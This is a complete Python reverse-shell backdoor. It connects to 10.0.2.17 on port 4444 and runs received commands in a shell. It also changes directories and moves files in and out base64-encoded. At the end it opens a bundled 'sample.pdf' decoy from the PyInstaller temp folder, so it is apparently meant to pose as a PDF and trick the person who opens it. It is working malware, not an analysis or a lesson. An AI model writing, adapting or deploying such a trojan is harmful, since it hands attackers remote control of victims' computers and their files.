import socket
import subprocess
import json
import shlex
import os
import base64
import sys  # Added missing import

class Backdoor:
    def __init__(self, ip, port):
        self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.connection.connect((ip, port))

    def execute_system_command(self, command):
        return subprocess.check_output(command, shell=True, universal_newlines=True)

    def reliable_send(self, data):
        if isinstance(data, bytes):
            data = data.decode()
        json_data = json.dumps(data)
        self.connection.send(json_data.encode())

    def reliable_receive(self):
        json_data = ""
        while True:
            received_data = self.connection.recv(1024).decode()
            if not received_data:
                break
            json_data += received_data
            try:
                return json.loads(json_data)
            except ValueError:
                continue

    def change_working_directory_to(self,path):
        os.chdir(path)
        return "[+] Changing woking directory to "+path

    def read_file(self, path):
        with open(path, "rb") as file:
            return base64.b64encode(file.read())

    def write_file(self,path,content):
        with open(path,"wb") as file:
            file.write(base64.b64decode(content))
            return "[+] Upload Successful"

    def run(self):
        while True:
            command = self.reliable_receive()
            try:
                if command[0] == "exit":
                    self.connection.close()
                    exit()
                elif command[0] == "cd" and len(command) > 1:
                    command_result = self.change_working_directory_to(command[1])
                elif command[0] == "download" and len(command) > 1 :
                    command_result = self.read_file(command[1])
                elif command[0] == "upload":
                    command_result = self.write_file(command[1],command[2])
                else:
                    command_result = self.execute_system_command(command)
            except Exception:
                command_result = "[-] Error during command execution."

            self.reliable_send(command_result)

# Fix subprocess typo and usage
file_name = sys._MEIPASS + "\\sample.pdf"
subprocess.Popen(file_name, shell=True)
backdoor = Backdoor('10.0.2.17', 4444)
backdoor.run()